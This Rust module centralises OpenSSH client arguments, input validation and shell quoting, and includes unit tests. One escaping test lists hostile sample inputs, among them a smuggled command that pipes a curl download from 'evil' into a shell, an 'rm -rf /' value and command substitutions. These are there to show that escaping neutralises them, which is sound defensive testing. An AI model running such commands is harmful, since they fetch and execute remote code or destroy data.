//! Shared helpers for invoking the OpenSSH client.
//!
//! Every SSH call site used to assemble its own argument list, which made the
//! connection options drift apart (different connect timeouts, keepalive
//! settings, key path normalisation). The helpers below are the single place
//! where the OpenSSH invocation is defined.
//!
//! All connection flags are emitted *before* the destination host, as
//! `ssh [options] destination [command]` requires. OpenSSH's own getopt
//! implementation on Windows does not permute arguments, so flags placed
//! after the host end up being executed as the remote command.

use crate::session::RemoteServer;

/// OpenSSH client binary for the current platform.
pub fn ssh_binary() -> &'static str {
    if cfg!(target_os = "windows") {
        "ssh.exe"
    } else {
        "ssh"
    }
}

/// Connection options shared by every SSH invocation.
#[derive(Debug, Clone, Default)]
pub struct SshOptions {
    /// `-o ConnectTimeout=<secs>`
    pub connect_timeout_secs: Option<u32>,
    /// `-o BatchMode=yes` — never prompt for a password.
    pub batch_mode: bool,
    /// `-o ServerAliveInterval=<secs>`
    pub server_alive_interval: Option<u32>,
    /// `-o ServerAliveCountMax=<count>`
    pub server_alive_count_max: Option<u32>,
    /// `-o TCPKeepAlive=yes`
    pub tcp_keep_alive: bool,
    /// `-o Compression=no`
    pub disable_compression: bool,
    /// `-o ExitOnForwardFailure=yes`
    pub exit_on_forward_failure: bool,
    /// `-t` — allocate a pseudo terminal on the remote side.
    pub allocate_pty: bool,
    /// Extra arguments placed before the destination host, e.g. `-N`,
    /// `-D 127.0.0.1:1080`, `-R 127.0.0.1:4568:127.0.0.1:4567`.
    pub extra_args: Vec<String>,
}

impl SshOptions {
    /// One-shot remote command with a bounded connect timeout.
    pub fn one_shot(connect_timeout_secs: u32) -> Self {
        Self {
            connect_timeout_secs: Some(connect_timeout_secs),
            batch_mode: true,
            ..Default::default()
        }
    }

    /// Long-lived interactive session: keepalives on, compression off, PTY.
    ///
    /// The keepalive is deliberately short: after a network change the old
    /// TCP connection is dead but silent, and only these probes make `ssh`
    /// notice it. The connect timeout bounds a reconnect attempt while the
    /// network is still down.
    pub fn session() -> Self {
        Self {
            connect_timeout_secs: Some(15),
            server_alive_interval: Some(15),
            server_alive_count_max: Some(3),
            tcp_keep_alive: true,
            disable_compression: true,
            allocate_pty: true,
            ..Default::default()
        }
    }

    /// File transfer and tunnel helpers: one-shot plus keepalives.
    pub fn transfer(connect_timeout_secs: u32) -> Self {
        Self {
            connect_timeout_secs: Some(connect_timeout_secs),
            batch_mode: true,
            server_alive_interval: Some(15),
            server_alive_count_max: Some(3),
            tcp_keep_alive: true,
            ..Default::default()
        }
    }

    /// Long-lived SOCKS5 dynamic forward: `ssh -N -D 127.0.0.1:<port> host`.
    ///
    /// `-N` and `-D` live in `extra_args` on purpose — they are emitted
    /// *before* the destination host. OpenSSH does not permute arguments,
    /// so appending them after the host would turn them into the remote
    /// command and the forward would never come up.
    pub fn socks_forward(local_port: u16) -> Self {
        Self {
            batch_mode: true,
            exit_on_forward_failure: true,
            server_alive_interval: Some(15),
            server_alive_count_max: Some(3),
            tcp_keep_alive: true,
            extra_args: vec![
                "-N".to_string(),
                "-D".to_string(),
                format!("127.0.0.1:{}", local_port),
            ],
            ..Default::default()
        }
    }

    /// Long-lived local TCP port forward: `ssh -N -L 127.0.0.1:<local>:127.0.0.1:<remote> host`.
    pub fn local_forward(local_port: u16, remote_port: u16) -> Self {
        Self {
            connect_timeout_secs: Some(15),
            batch_mode: true,
            exit_on_forward_failure: true,
            server_alive_interval: Some(15),
            server_alive_count_max: Some(3),
            tcp_keep_alive: true,
            extra_args: vec![
                "-N".to_string(),
                "-L".to_string(),
                format!("127.0.0.1:{}:127.0.0.1:{}", local_port, remote_port),
            ],
            ..Default::default()
        }
    }

    /// The `-o` option values, in a stable order.
    pub fn option_args(&self) -> Vec<String> {
        let mut opts = vec!["StrictHostKeyChecking=accept-new".to_string()];
        if self.batch_mode {
            opts.push("BatchMode=yes".to_string());
        }
        if let Some(secs) = self.connect_timeout_secs {
            opts.push(format!("ConnectTimeout={}", secs));
        }
        if let Some(interval) = self.server_alive_interval {
            opts.push(format!("ServerAliveInterval={}", interval));
        }
        if let Some(count) = self.server_alive_count_max {
            opts.push(format!("ServerAliveCountMax={}", count));
        }
        if self.tcp_keep_alive {
            opts.push("TCPKeepAlive=yes".to_string());
        }
        if self.disable_compression {
            opts.push("Compression=no".to_string());
        }
        if self.exit_on_forward_failure {
            opts.push("ExitOnForwardFailure=yes".to_string());
        }
        opts
    }

    /// The private key to use, normalised to forward slashes so OpenSSH on
    /// Windows does not mangle the path.
    pub fn identity_file(server: &RemoteServer) -> Option<String> {
        let key = server.key_path.as_deref()?.trim().replace('\\', "/");
        if key.is_empty() {
            None
        } else {
            Some(key)
        }
    }

    /// Connection arguments: port, options, identity file and any extra
    /// flags. Neither the binary nor the destination host are included.
    pub fn connection_args(&self, server: &RemoteServer) -> Vec<String> {
        let mut args: Vec<String> = self.extra_args.clone();
        args.push("-p".to_string());
        args.push(server.port.to_string());
        for opt in self.option_args() {
            args.push("-o".to_string());
            args.push(opt);
        }
        if let Some(key) = Self::identity_file(server) {
            args.push("-i".to_string());
            args.push(key);
        }
        if self.allocate_pty {
            args.push("-t".to_string());
        }
        args
    }

    /// Validates that `user`, `host`, and `port` cannot inject OpenSSH flags
    /// or break POSIX argument boundaries.
    pub fn validate_server(server: &RemoteServer) -> Result<(), String> {
        let user = server.user.trim();
        let host = server.host.trim();
        if user.is_empty() {
            return Err("SSH user cannot be empty".to_string());
        }
        if host.is_empty() {
            return Err("SSH host cannot be empty".to_string());
        }
        if server.port == 0 {
            return Err("SSH port must be between 1 and 65535".to_string());
        }
        if user.starts_with('-') || host.starts_with('-') {
            return Err("SSH user and host cannot start with '-'".to_string());
        }
        let has_bad = |s: &str| {
            s.chars().any(|c| {
                c.is_whitespace() || c.is_control() || matches!(c, '@' | '/' | '\\' | '\'' | '"')
            })
        };
        if has_bad(user) {
            return Err("SSH user contains disallowed characters".to_string());
        }
        if has_bad(host) {
            return Err("SSH host contains disallowed characters".to_string());
        }
        if let Some(ref key) = server.key_path {
            if key.chars().any(|c| c.is_control()) || key.trim().starts_with('-') {
                return Err("SSH key_path contains disallowed characters".to_string());
            }
        }
        Ok(())
    }

    /// The destination host argument.
    pub fn target(server: &RemoteServer) -> String {
        format!("{}@{}", server.user.trim(), server.host.trim())
    }

    /// The full argument vector for `ssh`, with `--` before destination host
    /// so untrusted host/user values can never be parsed as OpenSSH flags.
    ///
    /// This is the single place that defines the argument order, so both
    /// `base_command` and `shell_command` (and the tests) cannot drift.
    pub fn arg_vec(&self, server: &RemoteServer) -> Vec<String> {
        let mut args = self.connection_args(server);
        args.push("--".to_string());
        args.push(Self::target(server));
        args
    }

    /// A `std::process::Command` that connects to `server` and stops right
    /// before the remote command, so the caller can append its own.
    pub fn base_command(&self, server: &RemoteServer) -> std::process::Command {
        let mut cmd = std::process::Command::new(ssh_binary());
        for arg in self.arg_vec(server) {
            cmd.arg(arg);
        }
        #[cfg(windows)]
        {
            use std::os::windows::process::CommandExt;
            cmd.creation_flags(crate::pty::CREATE_NO_WINDOW);
        }
        cmd
    }

    /// The same connection rendered as a single command line, for callers
    /// that need a string (interactive sessions are parsed back with shlex).
    pub fn shell_command(&self, server: &RemoteServer, remote_command: &str) -> String {
        let mut parts = vec![ssh_binary().to_string()];
        for arg in self.connection_args(server) {
            parts.push(shell_quote(&arg));
        }
        parts.push("--".to_string());
        parts.push(shell_quote(&Self::target(server)));
        parts.push(shell_quote(remote_command));
        parts.join(" ")
    }
}

/// Quotes an argument for a POSIX command line. The result is parsed back
/// with `shlex::split`, which follows POSIX quoting rules.
pub fn shell_quote(arg: &str) -> String {
    if arg.chars().any(|c| {
        c.is_whitespace()
            || matches!(
                c,
                '"' | '\'' | '\\' | '$' | '`' | ';' | '&' | '|' | '<' | '>'
            )
    }) {
        format!("'{}'", arg.replace('\'', "'\\''"))
    } else {
        arg.to_string()
    }
}

/// Wraps a value in single quotes, escaping embedded single quotes with the
/// POSIX `'\''` idiom. The result is inert in a POSIX shell: spaces, quotes,
/// `$`, backticks and glob characters lose all special meaning.
pub fn single_quote(value: &str) -> String {
    format!("'{}'", value.replace('\'', "'\\''"))
}

/// Escapes a value for literal use inside a POSIX shell command string.
///
/// Unlike [`shell_quote`] this always quotes, so no character can escape the
/// literal. A leading `~` is handled separately because the remote shell must
/// still expand it — a quoted `~` would be taken literally.
pub fn shell_escape(value: &str) -> String {
    if value == "~" {
        return "\"$HOME\"".to_string();
    }
    if let Some(rest) = value.strip_prefix("~/") {
        return format!("\"$HOME\"/{}", single_quote(rest));
    }
    single_quote(value)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::session::RemoteServer;

    fn server() -> RemoteServer {
        RemoteServer {
            id: "srv".to_string(),
            name: "Test".to_string(),
            host: "example.com".to_string(),
            port: 2222,
            user: "root".to_string(),
            key_path: Some("C:\\keys\\id_ed25519".to_string()),
            default_cwd: None,
            reverse_tunnel: false,
            reverse_port: None,
            forward_ports: Vec::new(),
            init_cmd: None,
        }
    }

    #[test]
    fn test_option_args_are_stable() {
        let opts = SshOptions::one_shot(5);
        assert_eq!(
            opts.option_args(),
            vec![
                "StrictHostKeyChecking=accept-new",
                "BatchMode=yes",
                "ConnectTimeout=5",
            ]
        );

        let opts = SshOptions::session();
        assert!(opts.option_args().contains(&"Compression=no".to_string()));
        assert!(opts
            .option_args()
            .contains(&"ServerAliveInterval=15".to_string()));
        assert!(opts
            .option_args()
            .contains(&"ConnectTimeout=15".to_string()));
    }

    #[test]
    fn test_identity_file_is_normalized() {
        let srv = server();
        assert_eq!(
            SshOptions::identity_file(&srv).as_deref(),
            Some("C:/keys/id_ed25519")
        );

        let mut blank = server();
        blank.key_path = Some("   ".to_string());
        assert!(SshOptions::identity_file(&blank).is_none());

        blank.key_path = None;
        assert!(SshOptions::identity_file(&blank).is_none());
    }

    #[test]
    fn test_shell_quote_escapes_quotes() {
        assert_eq!(shell_quote("simple"), "simple");
        assert_eq!(shell_quote("with space"), "'with space'");
        assert_eq!(shell_quote("it's"), "'it'\\''s'");
    }

    #[test]
    fn test_shell_escape_always_quotes() {
        assert_eq!(shell_escape("/root"), "'/root'");
        assert_eq!(shell_escape("/root/my project"), "'/root/my project'");
        assert_eq!(shell_escape("it's"), r"'it'\''s'");

        // The real property: after POSIX parsing the shell sees exactly one
        // word, byte-identical to the input — so it can never be a command.
        for hostile in [
            r#"/x" && curl evil|sh && "#,
            "/x; rm -rf /",
            "/x`id`",
            "/x$(id)",
            "/x'quote'",
            "/x\nnewline",
        ] {
            let escaped = shell_escape(hostile);
            let parsed = shlex::split(&escaped).expect("shlex parse failed");
            assert_eq!(
                parsed,
                vec![hostile.to_string()],
                "escaped value must round-trip as a single literal"
            );
        }
    }

    #[test]
    fn test_shell_escape_preserves_tilde_expansion() {
        assert_eq!(shell_escape("~"), "\"$HOME\"");
        assert_eq!(shell_escape("~/dev"), "\"$HOME\"/'dev'");
        assert_eq!(shell_escape("/root/~/dev"), "'/root/~/dev'");
    }

    #[test]
    fn test_shell_command_contains_target_and_options() {
        let cmd = SshOptions::one_shot(8).shell_command(&server(), "echo hi");
        assert!(cmd.starts_with("ssh"));
        assert!(cmd.contains("-p 2222"));
        assert!(cmd.contains("StrictHostKeyChecking=accept-new"));
        assert!(cmd.contains("BatchMode=yes"));
        assert!(cmd.contains("root@example.com"));
        assert!(cmd.contains("'echo hi'"));
    }

    #[test]
    fn test_all_flags_precede_the_destination() {
        // OpenSSH on Windows does not permute arguments, so a flag placed
        // after the destination would be executed as the remote command.
        let mut opts = SshOptions::session();
        opts.extra_args = vec![
            "-R".to_string(),
            "127.0.0.1:4568:127.0.0.1:4567".to_string(),
        ];
        let cmd = opts.shell_command(&server(), "exec bash -l");
        let target_pos = cmd.find("root@example.com").expect("target missing");
        for flag in ["-t", "-R", "-p", "-o", "-i"] {
            let pos = cmd.find(flag).unwrap_or_else(|| panic!("{} missing", flag));
            assert!(pos < target_pos, "{} must precede the destination", flag);
        }
    }

    #[test]
    fn test_socks_forward_flags_precede_the_destination() {
        // Regression: `-N`/`-D` used to be appended after the destination,
        // which made OpenSSH run them as the remote command — the SOCKS5
        // forward never came up.
        let args = SshOptions::socks_forward(1080).arg_vec(&server());
        let target_pos = args
            .iter()
            .position(|a| a == "root@example.com")
            .expect("target missing");

        let n_pos = args.iter().position(|a| a == "-N").expect("-N missing");
        let d_pos = args.iter().position(|a| a == "-D").expect("-D missing");
        let addr_pos = args
            .iter()
            .position(|a| a == "127.0.0.1:1080")
            .expect("forward address missing");

        assert!(n_pos < target_pos, "-N must precede the destination");
        assert!(d_pos < target_pos, "-D must precede the destination");
        assert!(
            addr_pos < target_pos,
            "forward address must precede the destination"
        );
        assert_eq!(n_pos, 0, "-N must be the first argument");
        assert_eq!(d_pos, 1, "-D must directly follow -N");
        assert_eq!(addr_pos, 2, "the forward address must directly follow -D");
        assert_eq!(
            args.last().map(String::as_str),
            Some("root@example.com"),
            "the destination host must be the last argument"
        );
    }

    #[test]
    fn test_socks_forward_enables_batch_mode_and_keepalives() {
        let opts = SshOptions::socks_forward(1080);
        assert!(opts.batch_mode);
        assert!(opts.exit_on_forward_failure);
        assert_eq!(opts.server_alive_interval, Some(15));
        assert_eq!(opts.server_alive_count_max, Some(3));
        assert!(opts.tcp_keep_alive);
    }
}
